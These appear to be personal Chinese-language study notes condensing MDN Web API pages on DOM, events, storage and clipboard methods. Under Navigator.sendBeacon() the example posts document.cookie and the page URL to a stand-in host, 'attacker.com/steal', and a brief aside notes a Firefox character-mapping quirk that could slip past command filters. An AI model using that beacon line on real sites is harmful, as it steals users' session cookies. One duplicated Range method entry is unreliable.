# Web API

https://developer.mozilla.org/zh-CN/docs/Web/API

## HTMLSlotElement

https://developer.mozilla.org/zh-CN/docs/Web/API/HTMLSlotElement

影子 DOM API 的 `HTMLSlotElement` 接口用于访问 HTML `<slot>` 元素的名称和分配的节点。

### HTMLSlotElement: assignedNodes() method

https://developer.mozilla.org/en-US/docs/Web/API/HTMLSlotElement/assignedNodes

返回分配给该插槽的节点序列。

```js
assignedNodes()
assignedNodes(options)
```

## Web 组件

https://developer.mozilla.org/zh-CN/docs/Web/API/Web_components

### 使用自定义元素

https://developer.mozilla.org/zh-CN/docs/Web/API/Web_components/Using_custom_elements

创建自定义元素：即由 Web 开发人员定义行为的 HTML 元素，扩展了浏览器中可用的元素集。

#### 自定义元素的类型

有两种类型的自定义元素：
- 自定义内置元素（Customized built-in element）  
  继承自标准的 HTML 元素

- 独立自定义元素（Autonomous custom element）  
  继承自 HTML 元素基类 `HTMLElement`

#### 实现自定义元素

自定义元素作为一个类来实现

#### 自定义元素生命周期回调

自定义元素生命周期回调包括：
- `connectedCallback()`  
  每当元素添加到文档中时调用。

- `disconnectedCallback()`  
  每当元素从文档中移除时调用

#### 注册自定义元素

使自定义元素在页面中可用，调用 `Window.customElements` 的 `define()` 方法。

`define()` 方法接受以下参数：

- `name`  
    元素的名称。必须以小写字母开头，包含一个连字符，并符合规范中有效名称的定义中列出的一些其他规则。

- `constructor`  
    自定义元素的构造函数。

- `options`  
    仅对于自定义内置元素，这是一个包含单个属性 extends 的对象，该属性是一个字符串，命名了要扩展的内置元素。


## CSSStyleSheet

https://developer.mozilla.org/en-US/docs/Web/API/CSSStyleSheet

### CSSStyleSheet: CSSStyleSheet() constructor



## WheelEvent

https://developer.mozilla.org/zh-CN/docs/Web/API/WheelEvent

表示用户滚动鼠标滚轮或类似的输入设备时触发的事件。

## UI Events
### Key Values

https://developer.mozilla.org/zh-CN/docs/Web/API/UI_Events/Keyboard_event_key_values

键的标准键值

## Popover API

https://developer.mozilla.org/en-US/docs/Web/API/Popover_API

### 自动状态与“轻触关闭”

当弹出框元素使用 `popover` 或 `popover="auto"` 设置时，其具有自动状态：

- 弹出框可以被“轻触关闭”——这意味着你可以通过点击弹出框外部来隐藏它。
- 也可以使用浏览器特定的机制关闭弹出框，例如按下 `Esc` 键。
- 通常，同一时间只能显示一个 `auto` 弹出框——当已经显示一个弹出框时再显示第二个，会隐藏第一个。此规则的例外是存在嵌套的自动弹出框。更多细节参见“嵌套弹出框”小节。

> **注意：** `popover="auto"` 弹出框也会因文档中其他元素成功调用 `HTMLDialogElement.showModal()` 和 `Element.requestFullscreen()` 而被关闭。但请记住，对已显示的弹出框调用这些方法会导致失败，因为这些行为在已显示的弹出框上并不合理。不过，你可以对具有 `popover` 属性但当前未显示的元素调用它们。

自动状态适用于你只想一次显示单个弹出框的场景。也许你有多个教学 UI 消息想要显示，但不希望界面开始变得杂乱和令人困惑；或者你在显示状态消息，而新状态会覆盖之前的状态。

### 使用手动弹出框状态

自动状态的替代方案是**手动状态**，通过在弹出框元素上设置 `popover="manual"` 来实现：

在此状态下：

- 弹出框不能被“轻触关闭”，不过声明式显示/隐藏/切换按钮（如前所述）仍然有效。
- 可以同时显示多个独立的弹出框。

## SVGTextContentElement

### SVGTextContentElement: getComputedTextLength() method

表示该元素内文本的计算长度

```js
getComputedTextLength()
```

## SVGGraphicsElement

https://developer.mozilla.org/zh-CN/docs/Web/API/SVGGraphicsElement

表示 SVG 元素，其主要目的是将图形直接渲染到组中。

### getBBox

确定对象适合的最小矩形的坐标。

```js
getBBox()
getBBox(options)
```

## KeyboardEvent

### KeyboardEvent.key

只读属性返回用户按下的物理按键的值。它还与 `shiftKey` 等调节性按键的状态和键盘的区域、布局有关。

### KeyboardEvent.code

表示键盘上的物理键（与按键生成的字符相对），该值不会被键盘布局或修饰键的状态改变。

## 鼠标事件

### MouseEvent.button

只读属性，它返回一个值，代表用户按下并触发了事件的鼠标按键。

```js
var buttonPressed = instanceOfMouseEvent.button;
```

返回值，一个数值，代表按下的鼠标按键：

- `0`：主按键，通常指鼠标左键或默认值
- `1`：辅助按键，通常指鼠标滚轮中键
- `2`：次按键，通常指鼠标右键
- `3`：第四个按钮，通常指浏览器后退按钮
- `4`：第五个按钮，通常指浏览器的前进按钮


### MouseEvent：clientX 属性

只读属性提供了事件发生时应用程序视口内的水平坐标（而不是页面中的坐标）。

### MouseEvent.clientY

只读属性，它提供事件发生时的应用客户端区域的垂直坐标 (与页面坐标不同)。例如，当你点击客户端区域的左上角时，鼠标事件的 clientY 值为 0，这一值与页面是否有垂直滚动无关。

## MessageEvent

https://developer.mozilla.org/zh-CN/docs/Web/API/MessageEvent

### MessageEvent: source property

此功能在 [Web Workers] 中可用。

[`MessageEvent`] 接口的 **`source`** 只读属性是一个 `MessageEventSource`，表示消息的发出者。

值
- 一个 `MessageEventSource`（可以是 [`WindowProxy`]、[`MessagePort`] 或 [`ServiceWorker`] 对象），表示消息的发出者。

## Web Storage API

https://developer.mozilla.org/en-US/docs/Web/API/Web_Storage_API

Web Storage API 提供了浏览器可以存储键/值对的机制，其方式比使用 cookie 更直观。

### 概念与用法

Web Storage 中的两种机制如下：

- `sessionStorage` 按浏览器标签页和[源]进行分区。主文档以及所有嵌入的[浏览上下文]（iframe）按其源分组，每个源都可以访问自己独立的存储区域。关闭浏览器标签页会销毁与该标签页关联的所有 `sessionStorage` 数据。

- `localStorage` 仅按[源]进行分区。具有相同源的所有文档都可以访问同一个 `localStorage` 区域，并且即使浏览器关闭后重新打开，它也会持续存在。

这些机制可通过 [`Window.sessionStorage`] 和 [`Window.localStorage`] 属性使用。访问其中之一将返回一个 [`Storage`] 对象实例，通过该对象可以设置、获取和移除数据项。每个源的 `sessionStorage` 和 `localStorage` 使用不同的存储对象——它们独立运作并分别受控。

要了解使用这些 API 可用的存储量，以及超出存储限制时会发生什么，请参阅[存储配额和驱逐标准](https://developer.mozilla.org/en-US/docs/Web/API/Storage_API/Storage_quotas_and_eviction_criteria)。

Web Storage 中的 `sessionStorage` 和 `localStorage` 本质上都是同步的。这意味着当从这些存储机制中设置、获取或移除数据时，操作是同步执行的，会阻塞其他 JavaScript 代码的执行，直到操作完成。这种同步行为可能会影响 Web 应用程序的性能，尤其是在存储或获取大量数据时。

异步替代方案（如 [IndexedDB](https://developer.mozilla.org/en-US/docs/Web/API/IndexedDB_API)）可能更适合性能敏感或处理较大数据集的场景。这些替代方案允许非阻塞操作，从而实现更流畅的用户体验和更好的 Web 应用程序性能。

> **注意：**
> 如果用户[禁用了第三方 Cookie](https://support.mozilla.org/en-US/kb/third-party-cookies-firefox-tracking-protection)，则拒绝第三方 IFrame 访问 Web Storage。

### 确定第三方的存储访问权限

每个源都有自己的存储——这对 Web Storage 和[共享存储](https://developer.mozilla.org/en-US/docs/Web/API/Shared_Storage_API)都成立。但是，第三方（即嵌入式）代码对共享存储的访问取决于其[浏览上下文]。来自另一个源的第三方代码运行所在的上下文决定了该第三方代码的存储访问权限。

![一个方框图，显示一个名为 publisher.com 的顶层浏览上下文，其中嵌入了第三方内容](https://developer.mozilla.org/en-US/docs/Web/API/Web_Storage_API/embedded-content.png)

第三方代码可以通过使用 [`<script>`] 元素注入，或通过将 [`<iframe>`] 的源设置为包含第三方代码的站点，来添加到另一个站点。用于集成第三方代码的方法决定了该代码的浏览上下文。

- 如果第三方代码通过 `<script>` 元素添加到另一个站点，你的代码将在嵌入者的浏览上下文中执行。因此，当你调用 [`Storage.setItem()`] 或 [`SharedStorage.set()`] 时，键/值对将写入嵌入者的存储。从浏览器的角度来看，使用 `<script>` 标签时，第一方代码和第三方代码之间没有区别。

- 当第三方代码通过 `<iframe>` 添加到另一个站点时，`<iframe>` 内的代码将以 `<iframe>` 浏览上下文的源执行。如果 `<iframe>` 内的代码调用 [`Storage.setItem()`]，数据将写入 `<iframe>` 源的本地或会话存储。如果 `<iframe>` 代码调用 [`SharedStorage.set()`] ，数据将写入 `<iframe>` 源的共享存储。

### Web Storage 接口

**[`Storage`](https://developer.mozilla.org/en-US/docs/Web/API/Storage)**

- 允许你为特定域和存储类型（会话或本地）设置、获取和移除数据。

**[`Window`](https://developer.mozilla.org/en-US/docs/Web/API/Window)**

- Web Storage API 通过两个新属性扩展了 [`Window`] 对象——[`Window.sessionStorage`] 和 [`Window.localStorage`]——它们分别提供对当前域的会话和本地 [`Storage`] 对象的访问，以及一个 [`storage`] 事件处理器，在存储区域发生变化（例如存储了新项）时触发。

**[`StorageEvent`](https://developer.mozilla.org/en-US/docs/Web/API/StorageEvent)**

- 当存储区域发生变化时，会在文档的 `Window` 对象上触发 `storage` 事件。

### 示例

为了说明一些典型的 Web Storage 用法，我们创建了一个示例，命名为 [Web Storage Demo](https://github.com/mdn/dom-examples/tree/main/web-storage)。[落地页](https://mdn.github.io/dom-examples/web-storage/)提供了可用于自定义颜色、字体和装饰图像的控件。当你选择不同选项时，页面会立即更新；此外，你的选择会存储在 `localStorage` 中，因此当你离开页面后再次加载时，你的选择会被记住。

此外，我们还提供了一个[事件输出页面](https://mdn.github.io/dom-examples/web-storage/event.html)——如果你在另一个标签页中加载此页面，然后在落地页中更改你的选择，你将看到更新的存储信息在 [`StorageEvent`](https://developer.mozilla.org/en-US/docs/Web/API/StorageEvent) 触发时输出。

### 隐私浏览 / 无痕模式

隐私窗口、无痕模式以及类似命名的隐私浏览选项不会存储历史记录和 Cookie 等数据。在隐私模式下，`localStorage` 被视为 `sessionStorage`。存储 API 仍然可用且功能完整，但存储在隐私窗口中的所有数据会在浏览器或浏览器标签页关闭时删除。

## Storage

作为 Web Storage API 的接口，`Storage` 提供了访问特定域名下的会话存储或本地存储的功能，例如，可以添加、修改或删除存储的数据项。

- `Window.sessionStorage` 
  操作一个域名的会话存储，

- `Window.localStorage`
  操作一个域名的本地存储

### Storage.length

返回存储在一个给定的 `Storage` 对象中的数据项的数量。

### Storage.getItem()

当传递一个键名时，将返回该键的值；而如果在给定的 `Storage` 对象中不存在该键，则返回 `null`

```js
getItem(keyName)
```

### Storage.key()

当传递一个数字 n 时，返回给定存储对象中第 n 个键的名称。键的顺序取决于用户代理，所以你不应该依赖它。

```js
key(index)
```

下面的函数遍历本地存储键，并获得每个键的设定值：
```js
for (let i = 0; i < localStorage.length; i++) {
  let name = localStorage.key(i);
  let value = localStorage.getItem(name);
  console.log(name + ': ' + value);
}
```
## HTMLInputElement

### HTMLInputElement.select()

`HTMLInputElement.select()` 方法**选中**一个 `<textarea>` 元素或者一个带有 `text` 字段的 `<input>` 元素里的所有内容。

```js
element.select()
```

## Navigator

https://developer.mozilla.org/zh-CN/docs/Web/API/Navigator

`Navigator` 接口代表了用户代理的状态和身份，它允许脚本对其进行查询并注册自身以便执行某些活动。

可以通过 `window.navigator` 只读属性获取 `Navigator` 对象。

标准属性
- `Navigator.clipboard` 只读 安全上下文
  返回一个用于读写访问系统剪贴板内容的 Clipboard 对象。
- `Navigator.userAgent` 只读
  返回当前浏览器的用户代理。

### Navigator.sendBeacon() ⚔️ —— HTTP POST

https://developer.mozilla.org/zh-CN/docs/Web/API/Navigator/sendBeacon

`navigator.sendBeacon()` 方法可用于通过 HTTP POST 将少量数据 `异步` 传输到 Web 服务器。

```js
navigator.sendBeacon(url);
navigator.sendBeacon(url, data);
```

示例

```js
navigator.sendBeacon("https://attacker.com/steal",
    new URLSearchParams({
        "cookie": document.cookie,
        "url": window.location.href
    })
);
```

## Clipboard API

剪贴板 Clipboard API 提供了响应剪贴板命令（剪切、复制和粘贴）与异步读写系统剪贴板的能力。从权限 Permissions API 获取权限之后，才能访问剪贴板内容；如果用户没有授予权限，则不允许读取或更改剪贴板内容。

该 API 被设计用来取代使用 `document.execCommand()` 的剪贴板访问方式。

## Clipboard

Clipboard API 的 `Clipboard` 接口提供系统剪贴板读写访问的权限。这让 Web 应用程序可以实现剪切、复制和粘贴功能。

系统剪贴板暴露于全局属性 `Navigator.clipboard` 之中。

所有 Clipboard API 方法都是异步的；它们返回一个 `Promise` 对象，在剪贴板访问完成后被兑现。如果剪贴板访问被拒绝，`promise` 也会被拒绝。

### Clipboard：writeText()

https://developer.mozilla.org/zh-CN/docs/Web/API/Clipboard/writeText

`Clipboard` 接口的 `writeText()` 方法用于将指定文本写入系统剪贴板，并返回一个在剪贴板内容更新后兑现的 `Promise`。

```js
writeText(newClipText)
```

参数
- `newClipText`
    要写入剪贴板的字符串。


安全考虑
- 只能在安全上下文中读取剪贴板。

使用示例
```js
// 写入剪贴板需用户交互，设置事件监听器
// 此处设置一次性的点击事件监听器，点击任意位置即复制到粘贴板
document.addEventListener(
    'click', 
    (event) => {
        console.log('get click');
        navigator.clipboard.writeText(the_str);
        event.preventDefault();
    },
    { 
        once: true 
    }
);
```

##  Event

### Event.composedPath()

当对象数组调用该侦听器时返回事件路径。如果影子根节点被创建并且`ShadowRoot.mode`是关闭的，那么该路径不包括影子树中的节点。

```js
var composed = Event.composedPath();
```

> 注意，此处的事件拥有独特的时间限制（路径窗口），当使用节流时 event 路径将过期。需在等待回调前提取使用字段
> - [分发事件时 2.9.9 将清空路径](https://htmlspecs.com/dom/#dispatching-events)
> - [`composedPath()` 将读取（空）路径](https://htmlspecs.com/dom/#event-path)


`event.composedPath()` [或穿透力更强](https://github.com/mozilla-firefox/firefox/blob/46b47ff24af5662c33b8651a14f683c6eb03b1f6/browser/components/urlbar/content/UrlbarView.mjs#L4918-L4921)

```c
// Since the listener must be on the window use `event.composedPath()`
// instead of `event.target` to handle shadow DOM encapsulation while
// `event.target` may be retargeted to a shadow host.
const eventTarget = event.composedPath()[0];
```

### Event：target 属性

`Event` 接口的 `target` 只读属性是对事件被分派到的对象的引用。当事件处理器在事件的冒泡或捕获阶段被调用时，它与 `Event.currentTarget` 不同。

值
- 关联的 `EventTarget`。

### Event：preventDefault()

`Event` 接口的 `preventDefault()` 方法，阻止用户代理的默认动作执行（例如页面滚动、链接跳转或粘贴文本）

此事件仍会继续传播，除非碰到事件监听器调用 `stopPropagation()` 或 `stopImmediatePropagation()` 才停止传播。

对于不可取消的事件（例如通过 `EventTarget.dispatchEvent()` 分派的、没有指定 `cancelable: true` 的事件），调用 `preventDefault()` 没有任何效果。

```js
preventDefault()
```

#### event.stopPropagation

方法阻止捕获和冒泡阶段中当前事件的进一步传播。但是，它不能防止任何默认行为的发生；例如，对链接的点击仍会被处理。如果要停止这些行为，请参见 `preventDefault()` 方法，它可以阻止事件触发后默认动作的发生。它也不能阻止附加到相同元素的相同事件类型的其他事件处理器，如果要阻止这些处理器的运行，请参见 `stopImmediatePropagation()` 方法。

```js
event.stopPropagation();
```

## EventTarget

### EventTarget.addEventListener()

https://developer.mozilla.org/zh-CN/docs/Web/API/EventTarget/addEventListener

将指定的监听器注册到 `EventTarget` 上，当该对象触发指定的事件时，指定的回调函数就会被执行。

```js
addEventListener(type, listener); // 最常用
addEventListener(type, listener, options);
addEventListener(type, listener, useCapture);
```

参数
- `type`  
    表示监听事件类型的大小写敏感的字符串。

- `listener`  
    当所监听的事件类型触发时，会接收到一个事件通知（实现了 `Event` 接口的对象）对象。`listener` 必须是一个实现了 `EventListener` 接口的对象，或者是一个函数。有关回调本身的详细信息，请参阅事件监听回调

- `options` 可选  

    - `capture` 可选  
        一个布尔值，表示 `listener` 会在该类型的事件捕获阶段传播到该 `EventTarget` 时触发。
        > 取得后代事件，用于捕获不冒泡的事件

    - `once` 可选  
        一个布尔值，表示 `listener` 在添加之后最多只调用一次。如果为 `true`，`listener` 会在其被调用之后自动移除。

    - `signal` 可选  
        `AbortSignal`，该 `AbortSignal` 的 `abort()` 方法被调用时，监听器会被移除。
        > 避免重复添加监听器

### EventTarget.removeEventListener()

删除使用 `EventTarget.addEventListener()` 方法添加的事件。可以使用事件类型，事件侦听器函数本身，以及可能影响匹配过程的各种可选择的选项的组合来标识要删除的事件侦听器。

```js
removeEventListener(type, listener);
removeEventListener(type, listener, options);
removeEventListener(type, listener, useCapture);
```

## AbortSignal

https://developer.mozilla.org/zh-CN/docs/Web/API/AbortSignal

`AbortSignal` 接口表示一个信号对象，它允许你通过 `AbortController` 对象与异步操作（如 `Fetch` 请求）进行通信并在需要时将其中止。

## AbortController

### AbortController：AbortController() 构造函数

创建了一个新的 `AbortController` 实例。

```js
new AbortController()
```

### AbortController：signal 属性

只读属性 `signal` 返回一个 `AbortSignal` 实例对象，该对象可以根据需要与异步操作通信或终止异步操作。

### AbortController：abort() 方法

在一个异步操作完成之前中止它。它能够中止 `fetch` 请求、各种响应主体或者流的消耗。

```js
abort()
abort(reason)
```

## Comment

https://developer.mozilla.org/zh-CN/docs/Web/API/Comment

## Range

https://developer.mozilla.org/zh-CN/docs/Web/API/Range

`Range` 接口表示一个包含节点与文本节点的一部分的文档片段。

方法
- `Range.setStartBefore(referenceNode)`
  将 `Range` 的起始位置设置在参数的基准 `Node` 之前

- `Range.setStartAfter(referenceNode)`
  将 `Range` 的起始位置设置在参数的基准 `Node` 之后

- `Range.setEndAfter(referenceNode)`
  将 `Range` 的终止位置设置在参数的基准 `Node` 之前

- `Range.setEndAfter(referenceNode)`
  将 `Range` 的终止位置设置在参数的基准 `Node` 之后

### Range.toString() 

返回 `Range` 文本的字符串化器。

注意 `Range` 的内容会隐式调用 `toString()`

```js
toString()
```

### Range.cloneContents()

返回一个 `DocumentFragment`，它是 `Range` 中所有的 `Node` 对象的副本。
> 添加到容器元素内提取，或 XML 序列化

部分选中的节点包括使文档片段有效所需的父级标签。
> 自动包含先祖元素的闭合标签

```js
documentFragment = range.cloneContents();
```

## DocumentFragment

https://developer.mozilla.org/zh-CN/docs/Web/API/DocumentFragment

文档片段接口，表示一个没有父对象的最小文档对象。

> 注意，无 `innerHTML` 属性，读取结构需添加到元素再使用元素的 `innerHTML`。使其相对直接添加到容器 `div` `template` 更为繁琐

## Document

创建元素并添加到 DOM

```js
const form = document.createElement('form');
form.method = 'post';
document.documentElement.append(form);
```

### Document：createTreeWalker() 方法

https://developer.mozilla.org/zh-CN/docs/Web/API/Document/createTreeWalker

创建器方法返回新创建的 `TreeWalker` 对象。

```js
createTreeWalker(root)
createTreeWalker(root, whatToShow)
createTreeWalker(root, whatToShow, filter)
```

- `root`  
    表示 TreeWalker 对象的根节点的 Node

- `whatToShow` 可选  
    表示位掩码的 `unsigned long`。由 `NodeFilter` 的常属性组合而成。

- `filter` 可选  
    回调函数或含 `acceptNode()` 方法的对象。对于所接受的任意节点，将调用此函数或方法决定是否在迭代节点列表中包含此节点：

    - `NodeFilter.FILTER_ACCEPT` 包含此节点。
    - `NodeFilter.FILTER_REJECT` 不包含以此节点为根的子树中的任意节点。
    - `NodeFilter.FILTER_SKIP` 不包含此节点。

### Document：caretRangeFromPoint() 方法

返回指定坐标位置文档片段的 `Range` 对象。
> 更加详细

```js
caretRangeFromPoint(x, y)
```

### Document：scroll 事件

当文档视图滚动后，`scroll` 事件就会触发。要检测滚动何时结束，请参阅 `Document：scrollend` 事件。关于元素滚动，请参见 `Element：scroll` 事件。

```js
addEventListener("scroll", (event) => {});

onscroll = (event) => {};
```

### Document: scrollend event

当文档视图滚动完成时触发

```js
addEventListener("scrollend", (event) => { })
```

### Document：elementFromPoint() 方法

返回给定相对于视口的坐标点下最上层的 `Element`。

如果指定位置的元素属于另一个文档（例如 `<iframe>` 的文档），则会返回该文档的父元素（`<iframe>` 本身）。

```js
elementFromPoint(x, y)
```

[或拥有较高开销](https://github.com/mozilla-firefox/firefox/blob/46b47ff24af5662c33b8651a14f683c6eb03b1f6/toolkit/actors/PictureInPictureChild.sys.mjs#L1097-L1104)

```c
// We use winUtils.nodesFromRect instead of document.elementsFromPoint,
// since document.elementsFromPoint always flushes layout. ...
let elements = winUtils.nodesFromRect(
```

### Document：elementsFromPoint() 方法

返回一个包含指定坐标（相对于视口）处所有元素的数组。元素按照从视口最顶层到最底层的顺序排列。

```js
elementsFromPoint(x, y)
```

```js
// 选取顶层元素（详细）
document.elementsFromPoint(event.clientX, event.clientY)[0];
```

### Document：caretPositionFromPoint() 方法

返回一个 `CaretPosition` 对象，其中包含 DOM 节点以及该节点内光标和光标的字符偏移量。

```js
caretPositionFromPoint(x, y)
```

### Document：documentElement 属性

`Document.documentElement` 返回 `document` 的根元素（例如，HTML 文档的 `<html>` 元素）。


值
`Element` 对象。


### Document：createRange() 

返回一个新的 `Range` 对象。

```js
createRange();
```

### document.createComment

创建并返回一个注释节点。

```js
var commentNode = document.createComment(data)
```

参数
- `commentNode` 是一个注释节点。
- `data` 是一个字符串，包含了注释的内容。


### document.querySelector()

文档对象模型 `Document` 引用的 `querySelector()` 方法返回文档中与指定选择器或选择器组匹配的第一个 `Element` 对象。如果找不到匹配项，则返回 `null`。

```js
element = document.querySelector(selectors);
```

> css 选择器可使用伪类，不可使用伪元素

参数
- `selectors`
  包含一个或多个要匹配的选择器的字符串。该字符串必须是有效的 CSS 选择器字符串；如果不是，则抛出 SYNTAX_ERR 异常。

### document.execCommand

https://developer.mozilla.org/zh-CN/docs/Web/API/Document/execCommand

未标准化

已被弃用

不属于任何规范

`execCommand` 方法实现了多种不同的命令。其中一些命令提供对剪贴板的访问，另一些则用于编辑[表单输入]、[`contenteditable`] 元素或整个文档（当切换到[设计模式]时）。

若要访问剪贴板，推荐使用较新的 [Clipboard API]，而不是 `execCommand()`。

大多数命令会影响文档的[选区]。例如，一些命令（加粗、斜体等）会格式化当前选中的文本，而另一些命令会删除选区、插入新元素（替换选区）或影响整行（缩进）。只有当前活动的可编辑元素才能被修改，但某些命令（例如 `copy`）无需可编辑元素也能工作。

```js
execCommand(commandName, showDefaultUI, valueArgument)
```

参数
- `commandName`
  一个 `String`，命令的名称。可用命令列表请参阅 `命令` 。

- `aShowDefaultUI`
  一个 Boolean，是否展示用户界面，一般为 false。Mozilla 没有实现。

- `aValueArgument`
  一些命令（例如 `insertImage`）需要额外的参数（`insertImage` 需要提供插入 `image` 的 url），默认为 `null`。

命令
- `copy`
  拷贝当前**选中**内容到剪贴板。
- `insertHTML`
  在插入点插入一个 HTML 字符串（删除选中的部分）。需要 HTML 字符串作为参数。
- `insertImage`
  在插入点插入一张图片（删除选中的部分）。需要一个 URL 字符串作为参数。这个 URL 图片地址至少包含一个字符。空白字符也可以

> firefox 解析 `commandName` 并不使用 unicode，而是相近字符映射 `\u0130nsertHTML` 将被识别为 `insertHTML`

### createElement()

Document 接口的 `createElement()` 方法用于创建一个具有指定 localName 的 `HTMLElement`。
> 仅 `HTMLElement`，其他类型需使用 `createElementNS()`


如果 localName 无法被识别，该方法将创建一个 HTMLUnknownElement。

```js
createElement(localName)
createElement(localName, options)
```

参数
- `localName`
  一个指定要创建的元素类型的字符串。

返回值
- 新的 `Element`。

### Document.createElementNS()

创建一个具有指定的命名空间 URI 和限定名称的元素。
> 例如 svg 内元素

```js
let element =
document.createElementNS(namespaceURI, qualifiedName[, options]);
```

- `namespaceURI`  
    指定与元素相关联的“命名空间 URI”的字符串

- `qualifiedName`  
    指定要创建的元素的类型的字符串。

有效的命名空间 URL
- SVG - `http://www.w3.org/2000/svg`

## DOMRect

https://developer.mozilla.org/zh-CN/docs/Web/API/DOMRect

一个 DOMRect 代表一个矩形。

## Element

- `element.outerHTML` 属性
  获取描述元素（包括其后代）的序列化 HTML 片段。它也可以设置为用从给定字符串解析的节点替换元素。

### Element：getHTML() 方法

https://developer.mozilla.org/zh-CN/docs/Web/API/Element/getHTML

方法将元素的 DOM 序列化为 HTML 字符串。

该方法提供选项参数，可序列化作为影子根的子节点。

不带参数时，不会序列化作为影子根的子节点，行为与读取 `Element.innerHTML` 的值相同。

```js
getHTML(options)
```

- `options` 可选  
    含以下可选参数的选项对象：

    - `serializableShadowRoots`  
        指定是否包含 `serializable`影子根的布尔值，默认值为 `false`。
    
    - `shadowRoots`  
        要序列化的 `ShadowRoot` 对象数组。无论是否标记为 `serializable`，以及是公开还是不公开，都会包含它们。默认值为空数组。



### Element：assignedSlot 属性

只读属性返回一个 `HTMLSlotElement`，表示该节点插入其中的 `<slot>` 元素。
> 可用来判断当前元素是否被 `slot` 插入

### Element.localName

返回元素限定名的本地部分。

### Element：append() 方法

https://developer.mozilla.org/zh-CN/docs/Web/API/Element/append

方法在当前 `Element` 的最后一个子节点之后插入一组 `Node` 对象或字符串对象。被插入的字符串对象等价为 `Text` 节点。

其与 `Node.appendChild()` 的差异：
- `Element.append()` 允许附加字符串对象，而 `Node.appendChild()` 只接受 Node 对象。

- `Element.append()` 可以附加多个节点和字符串，而 `Node.appendChild()` 只能附加一个节点。

```js
append(param1)
append(param1, param2)
append(param1, param2, /* …, */ paramN)
```

### Element.matches()

如果元素被指定的选择器字符串选择，返回 `true`; 否则返回 `false`。
> 支持批量查询，使用 `,` 分隔

```js
matches(selectors)
```

### Element：mousedown 事件

在定点设备（如鼠标或触摸板）按钮在元素内按下时，会在该元素上触发。

```js
addEventListener("mousedown", (event) => {});

onmousedown = (event) => {};
```

### Element：contextmenu 事件

事件会在用户尝试打开上下文菜单时触发。该事件通常在鼠标点击右键或者按下键盘上的菜单键时被触发。

> 备注：Firefox 中的一个例外情况是：如果用户在右键单击时按住 Shift 键，则将显示上下文菜单，而不会触发 `contextmenu` 事件。
> - 当页面尝试完全禁用右键时，仍可使用组合键访问菜单

```js
addEventListener("contextmenu", (event) => {});

oncontextmenu = (event) => {};
```

### Element：pointermove 事件

`pointermove` 事件会在指针坐标变化，并且没有被浏览器的触摸动作取消时触发。

此事件与 `mousemove` 事件非常相似，但拥有更多特性。此事件能够以极高的速率触发

`pointerrawupdate` 与 `pointermove` 的区别在于它们的触发频率。浏览器可能会推迟 `pointermove` 事件以改善性能

### Element.tagName

返回当前元素的标签名

```js
elementName = element.tagName
```

### Element: keyup event

`keyup` 事件在按键被松开时触发。

`keydown` 和 `keyup` 事件提供指出哪个键被按下的代码，而 `keypress` 指出哪些字符被输入。

### Element.shadowRoot

只读属性，表示元素挂载的 `shadow root`。可以使用 `Element.attachShadow` 给一个已存在的元素添加 `shadow root`。

### Element.attachShadow()

方法给指定的元素挂载一个 Shadow DOM，并且返回对 `ShadowRoot` 的引用。

```js
attachShadow(options)
```

> 若元素无法挂载 shadow root，则构造 shadow root 父容器


参数
- `options`  
    - `mode`   
        指定 Shadow DOM 树封装模式的字符串
        > 已持有的对象仍可直接使用
        - `open`  
            可以从 js 外部访问根节点，例如使用 `Element.shadowRoot`

        - `closed`  
            拒绝从 js 外部访问关闭的 shadow root 节点

### Element：setAttribute() 方法

设置指定元素上的某个属性值。如果属性已经存在，则更新该值；否则，使用指定的名称和值添加一个新的属性。

```js
setAttribute(name, value)
```

### Element：mousemove 事件

事件在定点设备（通常指鼠标）的光标在元素内移动时，会在该元素上触发。

```js
addEventListener("mousemove", (event) => {});

onmousemove = (event) => {};
```

### Element.getBoundingClientRect()

方法返回一个 `DOMRect` 对象，其提供了元素的大小及其相对于视口的位置。

```js
getBoundingClientRect()
```

### element.innerHTML

属性设置或获取 HTML 语法表示的元素的后代。

如果要向一个元素中插入一段 HTML，而不是替换它的内容，那么请使用 `insertAdjacentHTML()` 方法。

```js
const content = element.innerHTML;
element.innerHTML = htmlString;
```

### Element：mouseover 事件

当一个定点设备（通常指鼠标）在一个元素本身或者其子元素上移动时，`mouseover` 事件在该元素上触发。

在类似 `addEventListener()` 这样的方法中使用事件名称，或者设置事件处理器属性。

```js
addEventListener("mouseover", (event) => {});

onmouseover = (event) => {};
```

### Element：mouseout 事件

在定点设备（通常是鼠标）移动至元素或其子元素之外时，会在该元素上触发。

### Element：input 事件

https://developer.mozilla.org/zh-CN/docs/Web/API/Element/input_event

当一个 `<input>`、`<select>` 或 `<textarea> `元素的 value 被修改时，会触发 input 事件。

> 每当元素的 `value` 改变，`input` 事件都会被触发。这与 `change` 事件不同。`change` 事件仅当 `value` 被提交时触发，如按回车键，从一个 `options` 列表中选择一个值等。

> 值改变可包含任意数量的字符，不限单个

### HTML 元素：change 事件

https://developer.mozilla.org/zh-CN/docs/Web/API/HTMLElement/change_event

当用户更改 `<input`>、`<select>` 和 `<textarea>` 元素的值时，`change` 事件在这些元素上触发。和 `input` 事件不同的是，并不是每次元素的 `value` 改变时都会触发 `change` 事件。

事件类型
- 通用 `Event`

### Element.before()

在当前节点之前插入一系列的 Node 或者字符串对象，

```js
before(param1)
before(param1, param2)
before(param1, param2, /* …, */ paramN)
```

### Element.after()

在当前节点之后插入一系列的 Node 或者字符串对象，

```js
after(node1)
after(node1, node2)
after(node1, node2, /* … ,*/ nodeN)
```

### Element.remove()

https://developer.mozilla.org/zh-CN/docs/Web/API/Element/remove

把对象从它所属的 DOM 树中删除。

```js
remove()
```

### Element.querySelector()

返回与指定的选择器组匹配的元素的后代的第一个元素。

```js
element = baseElement.querySelector(selectors);
```
- `element` 和 `baseElement` 是 `element` 对象。
- `selectors` 是一个 CSS 选择器字符串。

### Element.querySelectorAll()

https://developer.mozilla.org/zh-CN/docs/Web/API/Element/querySelectorAll

返回一个静态（非动态，non-live）的 `NodeList`，它包含所有元素的非动态节点，该元素来自与其匹配指定的 CSS 选择器组的元素。（基础元素本身不包括，即使它匹配。）

```js
elementList = baseElement.querySelectorAll(selectors);
```

- `elementList`  
    一个 non-live 的 `NodeList` 对象。

- `baseElement`  
    一个元素对象。

- `selectors`  
    一组 CSS 选择器，使用 `,` 分隔  

### Element.attributes

属性返回一个注册到指定节点的所有属性节点的实时集合。

### Element.getAttributeNames()

返回一个`Array`，该数组包含指定元素 `Element` 的所有属性名称，如果该元素不包含任何属性，则返回一个空数组。

```js
let attributeNames = element.getAttributeNames();
```

### Element.getAttribute()

